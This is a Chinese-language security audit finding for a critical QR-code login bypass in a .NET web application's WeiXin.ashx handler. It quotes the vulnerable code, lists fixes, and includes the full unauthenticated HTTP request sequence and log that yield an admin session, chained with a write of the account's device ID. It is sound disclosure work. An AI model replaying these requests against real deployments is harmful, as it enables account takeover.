# C-3 扫码登录绕过 → 任意账号会话

| 项 | 值 |
|---|---|
| **严重性** | Critical (CVSS 3.1 估算 9.8 — `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H`) |
| **漏洞类型** | CWE-287 认证不当 / CWE-639 越权访问 / CWE-330 使用不充分随机值 |
| **前置条件** | **无**，全程不需要任何有效会话 |
| **影响** | 伪造扫码链路，未授权获得任意账号（含 `admin`）的登录会话 |
| **位置** | `src/www.Controllers/WeiXin.cs:196-292` |
| **PCAP** | `pcap/C3-qr-login-bypass.pcapng`（13.7 KB） |
| **执行日志** | `pcap/C3-qr-login-bypass.log` |
| **重放脚本** | `probe_C3.sh` |
| **状态** | 已在本地实例复现 |

---

## 1. 漏洞代码

三个分支全在**未登录可访问**的 `AJAX/WeiXin.ashx` 上。`WeiXin.cs:196` 的 `Post()` 开头**没有任何登录检查**。

### ① `APP_QR_Get`（`WeiXin.cs:212-230`）—— 生成 scene

```csharp
string text5 = Guid.NewGuid().ToString("N");
string path = Path.Combine(AppContext.BaseDirectory, "wwwroot", "HRTL_Temp", text5 + ".txt");
Directory.CreateDirectory(Path.GetDirectoryName(path));
System.IO.File.Create(path).Close();          // 建一个空文件
QR_Get qR_Get2 = new QR_Get { scene_id = text5, img = Generate3(...) };
```

### ② `App_QR_Scan`（`WeiXin.cs:232-258`）—— 写入"扫码结果"

```csharp
string text12 = Request.Form["scene_id"];      // 其实是 "<guid><过期时间>"
string contents = Request.Form["Content"];     // ← 攻击者完全控制
string s = text12.Trim().Substring(32);        // 取后 32 位的过期时间
if (DateTime.Now < DateTime.Parse(s))
{
    string path2 = text12.Substring(0, 32) + ".txt";
    string path3 = Path.Combine(..., "HRTL_Temp", path2);
    if (System.IO.File.Exists(path3))
    {
        str = "True";
        await System.IO.File.WriteAllTextAsync(path3, contents);   // 原样写入
    }
}
```

**这一步本该只有"真正扫码的手机端"能调用，但它未鉴权。**

### ③ `App_QR_Scan_Ask`（`WeiXin.cs:260-292`）—— 换取会话

```csharp
string text2 = File.ReadAllText(Name).Trim();
if (text2.Trim().Split(',').Length == 3)
{
    string UserName = text2.Split(',')[0];   // 期望是 APP_DeviceID
    string userName = text2.Split(',')[1];   // 目标账号
    string PassWord = text2.Split(',')[2];   // 期望是 APP_OS

    Staff.Obj_Staff obj_Staff = sc.JsonToObj<Staff.Obj_Staff>(await h_Staff.Get_Content(userName));
    if (UserName.Trim() == obj_Staff.APP_DeviceID.Trim()
     && PassWord.Trim() == obj_Staff.APP_OS.Trim())          // ← 校验的是库里的可写字段
    {
        await sc.Set_A_Cache("HRTL_User", obj_Staff.UserName + "$,$" + obj_Staff.Name);  // 发会话
        str = "OK";
    }
}
```

**校验依据不是"谁扫了码"，而是数据库里 `APP_DeviceID` / `APP_OS` 两个字段的值** —— 而这两个字段可由客户端写入（见 **H-10**）。

## 2. 利用与证据

PCAP 中 4 个请求，**前 3 个都不带有效会话**：

```http
# step1 建 scene（无 Cookie）
POST /AJAX/WeiXin.ashx
Cate=APP_QR_Get
→ {"scene_id":"d4527ac531844d92be018ac5ebd59d5a", "img":"..."}

# step2 伪造扫码结果（无 Cookie，未鉴权）
POST /AJAX/WeiXin.ashx
Cate=App_QR_Scan
scene_id=d4527ac531844d92be018ac5ebd59d5a2099-01-01T00:00:00
Content=QRDEV01,admin,Android
→ True

# step3 凭 scene 换会话（Cookie 必须等于 scene_id）
POST /AJAX/WeiXin.ashx
Cookie: userToken=d4527ac531844d92be018ac5ebd59d5a
Cate=App_QR_Scan_Ask&scene_id=d4527ac531844d92be018ac5ebd59d5a
→ OK

# step4 验证身份
POST /AJAX/Data.ashx
Cookie: userToken=d4527ac531844d92be018ac5ebd59d5a
FormName=Index&Data=M
→ {"User":{"UserName":"admin","Name":"管理员", ...}}
```

完整执行日志：

```
[setup] admin APP_DeviceID=QRDEV01 APP_OS=Android
-- step1 APP_QR_Get 生成 scene (无 Cookie) --
scene_id=d4527ac531844d92be018ac5ebd59d5a
-- step2 App_QR_Scan 写入扫码结果 (无鉴权, 内容=设备ID,账号,OS) --
True
-- step3 App_QR_Scan_Ask 凭 scene 换会话 --
OK
-- step4 身份验证 --
{"User":{"UserName":"admin","AccountStatus":"启用","Name":"管理员", ...}}
```

### 前置条件说明（诚实标注）

本次演示把一个前提显式写成"admin 的 `APP_DeviceID=QRDEV01`"。这一步本身**也是未授权的**：`WeiXin.cs:120-127` 的 `Cate=Login / Cate=M` 分支在未登录状态下调用 `Staff.Set_Update(obj_Staff4)`，其中 `obj_Staff4.UserName` 与 `APP_DeviceID`/`APP_OS` 均取自请求体，且 `Set_Update` 的 WHERE 是 `WHERE [UserName]=<请求体里的用户名>` —— **可对任意账号（含 admin）写入这两个字段**。该写入受 `HRTL_Cache` 的 30 分钟缓存窗口影响，需要一次缓存失效（实测通过任意写 `Cache/P_GetAllStaff.txt` 触发，而 **C-7** 已提供该能力）。

因此完整攻击链是：**未授权写 `APP_DeviceID`（C-6）→ 未授权伪造扫码（C-3）→ 未授权 admin 会话**，全程不需要任何口令或有效会话。

## 3. 危害

- 未授权获取任意账号会话，包括 `admin`；
- 不依赖口令，不受"强密码策略"约束；
- 与 **C-2** 效果等价但**连初始账号都不需要**，危害更高。

## 4. 修复

按严重程度排序：

1. **`App_QR_Scan` 必须鉴权**：只有持有有效移动端会话（且该会话的 `APP_DeviceID` 与 scene 绑定）的客户端才能写入扫码结果；
2. **scene 必须是一次性、强随机、服务端绑定**：`Guid.NewGuid()` 尚可，但必须记录"由哪个未认证请求创建"并绑定一个服务端 secret，`Scan_Ask` 校验的是该 secret，**而不是库里可被客户端写入的 `APP_DeviceID`/`APP_OS`**；
3. **`App_QR_Scan_Ask` 的 Cookie 不应作为身份凭据**：当前把 `userToken == scene_id` 当校验，等价于"知道 scene 就能换会话"，而 scene 是攻击者自己申请的；
4. **二维码场景必须有过期时间且服务端存储**，不接受客户端传入的过期时间（当前 `scene_id` 后 32 位由客户端拼，可任意延长到 2099 年）；
5. `APP_DeviceID` / `APP_OS` 改为**服务端生成、只读**，客户端不可写（见 H-10 修复）；
6. 该接口应加图形验证码 + 按 IP 限流，防止批量申请 scene。
